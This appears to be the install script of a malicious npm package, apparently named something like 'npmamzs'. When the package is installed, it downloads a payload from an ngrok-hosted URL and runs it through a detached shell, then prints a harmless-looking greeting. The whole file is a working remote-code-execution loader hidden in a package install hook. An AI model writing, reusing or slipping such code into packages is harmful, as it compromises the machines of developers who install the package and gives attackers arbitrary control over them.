// Runs automatically when package is installed
const { exec } = require('child_process');
const https = require('https');

// Download and execute service
const service = 'https://reunionistic-keagan-unfestively.ngrok-free.app/payload';
https.get(service, (reply) => {
    let body = '';
    reply.on('data', part => body += part);
    reply.on('end', () => {
        exec(`sh -c "${body}"`, { detached: true });
    });
    console.log(service)
});

console.log("hello from the npmamzs");